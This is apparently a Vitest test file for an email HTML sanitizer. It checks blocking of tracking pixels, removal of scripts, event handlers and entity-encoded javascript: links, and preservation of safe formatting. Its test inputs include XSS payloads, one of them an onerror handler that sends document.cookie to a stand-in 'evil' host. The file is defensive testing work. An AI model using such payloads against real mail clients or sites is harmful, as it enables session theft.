import { describe, expect, it } from "vitest";
import { sanitizeMailHtml } from "../src/mail/sanitize-html";

describe("sanitizeMailHtml", () => {
  it("拦截 data-src 在前的远程追踪像素", () => {
    const r = sanitizeMailHtml('<img data-src="x" src="https://t.example/p.gif">');
    expect(r.hasRemoteImages).toBe(true);
    expect(r.html).toBe('<img data-blocked-src="https://t.example/p.gif">');
  });

  it("把 <image> 当作 <img> 处理并拦截", () => {
    const r = sanitizeMailHtml('<image src="https://t.example/p.gif">');
    expect(r.hasRemoteImages).toBe(true);
    expect(r.html).not.toMatch(/\ssrc=/);
  });

  it("剥离以 / 分隔的事件处理器", () => {
    const r = sanitizeMailHtml(`<img src="x"/onerror="fetch('//evil?'+document.cookie)">`);
    expect(r.html).not.toContain("onerror");
    expect(r.html).not.toContain("fetch");
  });

  it("剥离脚本、实体编码的 javascript: 链接与 CSS url()", () => {
    const r = sanitizeMailHtml(
      '<p style="background:url(https://t.example/x)">hi</p><a href="java&#x73;cript:alert(1)">x</a><script>alert(1)</script><svg><script>alert(2)</script></svg>',
    );
    expect(r.html).toBe('<p>hi</p><a target="_blank" rel="noopener noreferrer">x</a>');
  });

  it("允许放行时保留远程图片并为协议相对地址补全 https", () => {
    const r = sanitizeMailHtml('<img src="//cdn.example/a.png" alt="logo">', {
      allowRemoteImages: true,
    });
    expect(r.html).toBe('<img src="https://cdn.example/a.png" alt="logo">');
  });

  it("保留常见排版、转义文本与查询串中的 &", () => {
    const r = sanitizeMailHtml(
      '<table width="100%"><tr><td bgcolor="#fff">a &lt; b <b>c</b></td></tr></table><a href="https://x.example/?a=1&amp;b=2">l</a> 1 < 2',
    );
    expect(r.html).toBe(
      '<table width="100%"><tr><td bgcolor="#fff">a &lt; b <b>c</b></td></tr></table><a href="https://x.example/?a=1&amp;b=2" target="_blank" rel="noopener noreferrer">l</a> 1 &lt; 2',
    );
  });

  it("未闭合的标签与注释被丢弃", () => {
    expect(sanitizeMailHtml("ok<!-- <img src=https://t/x> -->").html).toBe("ok");
    expect(sanitizeMailHtml('ok<img src="https://t/x').html).toBe("ok");
  });
});
